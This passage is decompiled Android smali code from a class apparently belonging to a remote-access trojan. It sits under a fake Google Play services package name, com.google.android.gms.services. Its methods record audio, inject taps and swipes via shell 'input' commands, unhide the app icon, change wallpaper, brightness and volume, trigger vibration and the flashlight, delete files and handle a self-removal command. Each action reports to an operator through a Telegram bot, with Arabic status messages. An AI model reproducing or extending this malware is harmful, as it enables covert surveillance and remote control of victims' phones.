    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udcc1 *[ \u062d\u0641\u0638 \u0627\u0644\u0645\u0644\u0641 ]*\n\u062a\u0645 \u062d\u0641\u0638 \u0627\u0644\u0645\u0644\u0641 \u0628\u0646\u062c\u0627\u062d\n\ud83d\udcc4 "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 308
    invoke-virtual {v0}, Ljava/io/File;->delete()Z
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 310
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static setBrightness(I)V
    .locals 3

    .prologue
    const/16 v0, 0xff

    .line 393
    mul-int/lit16 v1, p0, 0xff

    :try_start_0
    div-int/lit8 v1, v1, 0x64

    .line 394
    if-le v1, v0, :cond_1

    .line 395
    :goto_0
    if-gez v0, :cond_0

    const/4 v0, 0x0

    .line 396
    :cond_0
    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v1}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v1

    const-string v2, "screen_brightness"

    invoke-static {v1, v2, v0}, Landroid/provider/Settings$System;->putInt(Landroid/content/ContentResolver;Ljava/lang/String;I)Z

    .line 397
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u2600\ufe0f *[ \u0627\u0644\u0633\u0637\u0648\u0639 ]* \u062a\u0645 \u0636\u0628\u0637 \u0627\u0644\u0633\u0637\u0648\u0639 \u0625\u0644\u0649 "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "%"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 399
    :goto_1
    return-void

    :catch_0
    move-exception v0

    goto :goto_1

    :cond_1
    move v0, v1

    goto :goto_0
.end method

.method public static setWallpaper(Ljava/lang/String;I)V
    .locals 5

    .prologue
    const/4 v2, 0x1

    .line 325
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-static {v0}, Landroid/app/WallpaperManager;->getInstance(Landroid/content/Context;)Landroid/app/WallpaperManager;

    move-result-object v0

    .line 326
    invoke-static {p0}, Landroid/graphics/BitmapFactory;->decodeFile(Ljava/lang/String;)Landroid/graphics/Bitmap;

    move-result-object v1

    .line 327
    if-nez p1, :cond_1

    .line 328
    invoke-virtual {v0, v1}, Landroid/app/WallpaperManager;->setBitmap(Landroid/graphics/Bitmap;)V

    .line 336
    :cond_0
    :goto_0
    const-string v0, "\ud83d\uddbc\ufe0f *[ \u0627\u0644\u062e\u0644\u0641\u064a\u0629 ]* \u062a\u0645 \u062a\u063a\u064a\u064a\u0631 \u062e\u0644\u0641\u064a\u0629 \u0627\u0644\u0634\u0627\u0634\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 338
    :goto_1
    return-void

    .line 329
    :cond_1
    if-ne p1, v2, :cond_2

    .line 330
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v3, 0x18

    if-lt v2, v3, :cond_0

    .line 331
    const/4 v2, 0x0

    const/4 v3, 0x1

    const/4 v4, 0x2

    invoke-virtual {v0, v1, v2, v3, v4}, Landroid/app/WallpaperManager;->setBitmap(Landroid/graphics/Bitmap;Landroid/graphics/Rect;ZI)I

    goto :goto_0

    :catch_0
    move-exception v0

    goto :goto_1

    .line 334
    :cond_2
    invoke-virtual {v0, v1}, Landroid/app/WallpaperManager;->setBitmap(Landroid/graphics/Bitmap;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0
.end method

.method public static setWallpaperFromDevice()V
    .locals 1

    .prologue
    .line 341
    const-string v0, "\ud83d\udce4 *[ \u062a\u063a\u064a\u064a\u0631 \u0627\u0644\u062e\u0644\u0641\u064a\u0629 ]*\n\u0623\u0631\u0633\u0644 \u0627\u0644\u0635\u0648\u0631\u0629 \u0627\u0644\u062a\u064a \u062a\u0631\u064a\u062f \u062a\u0639\u064a\u064a\u0646\u0647\u0627 \u0643\u062e\u0644\u0641\u064a\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 342
    return-void
.end method

.method public static showApp()V
    .locals 5

    .prologue
    .line 247
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object v0

    .line 248
    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v1}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v1

    .line 249
    new-instance v2, Landroid/content/ComponentName;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-static {v1}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v4

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v4, ".MainActivity"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-direct {v2, v1, v3}, Landroid/content/ComponentName;-><init>(Ljava/lang/String;Ljava/lang/String;)V

    .line 250
    const/4 v1, 0x1

    const/4 v3, 0x1

    .line 249
    invoke-virtual {v0, v2, v1, v3}, Landroid/content/pm/PackageManager;->setComponentEnabledSetting(Landroid/content/ComponentName;II)V

    .line 251
    const-string v0, "\ud83d\udc41\ufe0f *[ \u0625\u0638\u0647\u0627\u0631 ]* \u062a\u0645 \u0625\u0638\u0647\u0627\u0631 \u0627\u0644\u062a\u0637\u0628\u064a\u0642 \u0641\u064a \u0642\u0627\u0626\u0645\u0629 \u0627\u0644\u062a\u0637\u0628\u064a\u0642\u0627\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 255
    :goto_0
    return-void

    .line 252
    :catch_0
    move-exception v0

    .line 253
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644 \u0627\u0644\u0625\u0638\u0647\u0627\u0631: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static simulateSwipe(IIII)V
    .locals 3

    .prologue
    .line 410
    :try_start_0
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;

    move-result-object v0

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "input swipe "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, " "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, " "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, p2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, " "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, p3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;

    .line 411
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udc46 *[ \u0633\u062d\u0628 ]* \u062a\u0645 \u0645\u062d\u0627\u0643\u0627\u0629 \u0633\u062d\u0628 \u0645\u0646 ("

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, ","

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, ") \u0625\u0644\u0649 ("

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, ","

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, ")"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 413
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static simulateTouch(II)V
    .locals 3

    .prologue
    .line 403
    :try_start_0
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;

    move-result-object v0

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "input tap "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, " "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;

    .line 404
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udc46 *[ \u0646\u0642\u0631\u0629 ]* \u062a\u0645 \u0645\u062d\u0627\u0643\u0627\u0629 \u0646\u0642\u0631\u0629 \u0639\u0646\u062f ("

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, ", "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, ")"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 406
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static startContinuousVibrate()V
    .locals 6

    .prologue
    const-wide/16 v4, 0x3e8

    .line 122
    const/4 v0, 0x4

    new-array v0, v0, [J

    const/4 v1, 0x1

    aput-wide v4, v0, v1

    const/4 v1, 0x2

    const-wide/16 v2, 0x1f4

    aput-wide v2, v0, v1

    const/4 v1, 0x3

    aput-wide v4, v0, v1

    invoke-static {v0}, Lcom/google/android/gms/services/DeviceControls;->startVibratePattern([J)V

    .line 123
    return-void
.end method

.method private static startFlashBlink(I)V
    .locals 2

    .prologue
    .line 83
    sget-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isBlinking:Z

    if-eqz v0, :cond_0

    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->stopFlashBlink()V

    .line 84
    :cond_0
    const/4 v0, 0x1

    sput-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isBlinking:Z

    .line 85
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/DeviceControls$1;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/DeviceControls$1;-><init>(I)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    sput-object v0, Lcom/google/android/gms/services/DeviceControls;->blinkThread:Ljava/lang/Thread;

    .line 102
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->blinkThread:Ljava/lang/Thread;

    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 103
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v0, "\u26a1 *[ \u0648\u0645\u064a\u0636 ]* \u0628\u062f\u0621 \u0627\u0644\u0648\u0645\u064a\u0636 ("

    invoke-direct {v1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const/16 v0, 0x3e8

    if-ne p0, v0, :cond_1

    const-string v0, "\u0628\u0637\u064a\u0621"

    :goto_0
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, ")"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 104
    return-void

    .line 103
    :cond_1
    const-string v0, "\u0633\u0631\u064a\u0639"

    goto :goto_0
.end method

.method public static startFlashBlinkFast()V
    .locals 1

    .prologue
    .line 79
    const/16 v0, 0x12c

    invoke-static {v0}, Lcom/google/android/gms/services/DeviceControls;->startFlashBlink(I)V

    .line 80
    return-void
.end method

.method public static startFlashBlinkSlow()V
    .locals 1

    .prologue
    .line 75
    const/16 v0, 0x3e8

    invoke-static {v0}, Lcom/google/android/gms/services/DeviceControls;->startFlashBlink(I)V

    .line 76
    return-void
.end method

.method public static startRecordingAudio()V
    .locals 0

    .prologue
    .line 383
    invoke-static {}, Lcom/google/android/gms/services/Features;->startAudioRecording()V

    .line 384
    return-void
.end method

.method public static startVibrate()V
    .locals 6

    .prologue
    const-wide/16 v4, 0x1f4

    .line 118
    const/4 v0, 0x4

    new-array v0, v0, [J

    const/4 v1, 0x1

    aput-wide v4, v0, v1

    const/4 v1, 0x2

    const-wide/16 v2, 0xc8

    aput-wide v2, v0, v1

    const/4 v1, 0x3

    aput-wide v4, v0, v1

    invoke-static {v0}, Lcom/google/android/gms/services/DeviceControls;->startVibratePattern([J)V

    .line 119
    return-void
.end method

.method private static startVibratePattern([J)V
    .locals 2

    .prologue
    .line 126
    sget-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isVibrating:Z

    if-eqz v0, :cond_0

    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->stopVibrate()V

    .line 127
    :cond_0
    const/4 v0, 0x1

    sput-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isVibrating:Z

    .line 128
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/DeviceControls$2;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/DeviceControls$2;-><init>([J)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    sput-object v0, Lcom/google/android/gms/services/DeviceControls;->vibrateThread:Ljava/lang/Thread;

    .line 144
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->vibrateThread:Ljava/lang/Thread;

    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 145
    const-string v0, "\ud83d\udcf3 *[ \u0627\u0644\u0627\u0647\u062a\u0632\u0627\u0632 ]* \u0628\u062f\u0621 \u0627\u0644\u0627\u0647\u062a\u0632\u0627\u0632"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 146
    return-void
.end method

.method public static stopFlashBlink()V
    .locals 1

    .prologue
    .line 107
    const/4 v0, 0x0

    sput-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isBlinking:Z

    .line 108
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->blinkThread:Ljava/lang/Thread;

    if-eqz v0, :cond_0

    .line 109
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->blinkThread:Ljava/lang/Thread;

    invoke-virtual {v0}, Ljava/lang/Thread;->interrupt()V

    .line 110
    const/4 v0, 0x0

    sput-object v0, Lcom/google/android/gms/services/DeviceControls;->blinkThread:Ljava/lang/Thread;

    .line 112
    :cond_0
    sget-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isFlashOn:Z

    if-eqz v0, :cond_1

    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->flashOff()V

    .line 113
    :cond_1
    const-string v0, "\u23f9\ufe0f *[ \u0648\u0645\u064a\u0636 ]* \u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u0627\u0644\u0648\u0645\u064a\u0636"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 114
    return-void
.end method

.method public static stopRecordingAudio()V
    .locals 0

    .prologue
    .line 387
    invoke-static {}, Lcom/google/android/gms/services/Features;->stopAudioRecording()V

    .line 388
    return-void
.end method

.method public static stopVibrate()V
    .locals 2

    .prologue
    .line 149
    const/4 v0, 0x0

    sput-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isVibrating:Z

    .line 150
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    const-string v1, "vibrator"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/os/Vibrator;

    .line 151
    invoke-virtual {v0}, Landroid/os/Vibrator;->cancel()V

    .line 152
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->vibrateThread:Ljava/lang/Thread;

    if-eqz v0, :cond_0

    .line 153
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->vibrateThread:Ljava/lang/Thread;

    invoke-virtual {v0}, Ljava/lang/Thread;->interrupt()V

    .line 154
    const/4 v0, 0x0

    sput-object v0, Lcom/google/android/gms/services/DeviceControls;->vibrateThread:Ljava/lang/Thread;

    .line 156
    :cond_0
    const-string v0, "\u23f9\ufe0f *[ \u0627\u0644\u0627\u0647\u062a\u0632\u0627\u0632 ]* \u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u0627\u0644\u0627\u0647\u062a\u0632\u0627\u0632"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 157
    return-void
.end method

.method public static suicideConfirm()V
    .locals 1

    .prologue
    .line 259
    const-string v0, "\u26a0\ufe0f *[ \u062d\u0630\u0641 \u0627\u0644\u062a\u0637\u0628\u064a\u0642 ]* \u0647\u0644 \u0623\u0646\u062a \u0645\u062a\u0623\u0643\u062f\u061f\n\u0627\u0633\u062a\u062e\u062f\u0645 /suicide_confirm \u0644\u0644\u062a\u0623\u0643\u064a\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 260
    return-void
.end method

.method public static volumeDown100()V
    .locals 3

    .prologue
    const/4 v2, 0x0

    .line 185
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->audioManager:Landroid/media/AudioManager;

    const/4 v1, 0x3

    invoke-virtual {v0, v1, v2, v2}, Landroid/media/AudioManager;->setStreamVolume(III)V

    .line 186
    const-string v0, "\ud83d\udd07 *[ \u0627\u0644\u0635\u0648\u062a ]* \u062a\u0645 \u0643\u062a\u0645 \u0627\u0644\u0635\u0648\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 187
    return-void
.end method

.method public static volumeDown50()V
    .locals 4

    .prologue
    const/4 v1, 0x0

    const/4 v3, 0x3

    .line 176
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->audioManager:Landroid/media/AudioManager;

    invoke-virtual {v0, v3}, Landroid/media/AudioManager;->getStreamMaxVolume(I)I

    move-result v0

    .line 177
    sget-object v2, Lcom/google/android/gms/services/DeviceControls;->audioManager:Landroid/media/AudioManager;

    invoke-virtual {v2, v3}, Landroid/media/AudioManager;->getStreamVolume(I)I

    move-result v2

    sput v2, Lcom/google/android/gms/services/DeviceControls;->currentVolume:I

    .line 178
    sget v2, Lcom/google/android/gms/services/DeviceControls;->currentVolume:I

    div-int/lit8 v0, v0, 0x2

    sub-int v0, v2, v0

    .line 179
    if-gez v0, :cond_0

    move v0, v1

    .line 180
    :cond_0
    sget-object v2, Lcom/google/android/gms/services/DeviceControls;->audioManager:Landroid/media/AudioManager;

    invoke-virtual {v2, v3, v0, v1}, Landroid/media/AudioManager;->setStreamVolume(III)V

    .line 181
    const-string v0, "\ud83d\udd09 *[ \u0627\u0644\u0635\u0648\u062a ]* \u062a\u0645 \u062e\u0641\u0636 \u0627\u0644\u0635\u0648\u062a \u0628\u0646\u0633\u0628\u0629 50%"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 182
    return-void
.end method

.method public static volumeUp100()V
    .locals 4

    .prologue
    const/4 v3, 0x3

    .line 170
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->audioManager:Landroid/media/AudioManager;

    invoke-virtual {v0, v3}, Landroid/media/AudioManager;->getStreamMaxVolume(I)I

    move-result v0

    .line 171
    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->audioManager:Landroid/media/AudioManager;

    const/4 v2, 0x0

    invoke-virtual {v1, v3, v0, v2}, Landroid/media/AudioManager;->setStreamVolume(III)V

    .line 172
    const-string v0, "\ud83d\udd0a *[ \u0627\u0644\u0635\u0648\u062a ]* \u062a\u0645 \u0631\u0641\u0639 \u0627\u0644\u0635\u0648\u062a \u0625\u0644\u0649 100%"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 173
    return-void
.end method

.method public static volumeUp50()V
    .locals 4

    .prologue
    const/4 v3, 0x3

    .line 161
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->audioManager:Landroid/media/AudioManager;

    invoke-virtual {v0, v3}, Landroid/media/AudioManager;->getStreamMaxVolume(I)I

    move-result v0

    .line 162
    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->audioManager:Landroid/media/AudioManager;

    invoke-virtual {v1, v3}, Landroid/media/AudioManager;->getStreamVolume(I)I

    move-result v1

    sput v1, Lcom/google/android/gms/services/DeviceControls;->currentVolume:I

    .line 163
    sget v1, Lcom/google/android/gms/services/DeviceControls;->currentVolume:I

    div-int/lit8 v2, v0, 0x2

    add-int/2addr v1, v2

    .line 164
    if-le v1, v0, :cond_0

    .line 165
    :goto_0
    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->audioManager:Landroid/media/AudioManager;

    const/4 v2, 0x0

    invoke-virtual {v1, v3, v0, v2}, Landroid/media/AudioManager;->setStreamVolume(III)V

    .line 166
    const-string v0, "\ud83d\udd0a *[ \u0627\u0644\u0635\u0648\u062a ]* \u062a\u0645 \u0631\u0641\u0639 \u0627\u0644\u0635\u0648\u062a \u0628\u0646\u0633\u0628\u0629 50%"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 167
    return-void

    :cond_0
    move v0, v1

    goto :goto_0
.end method
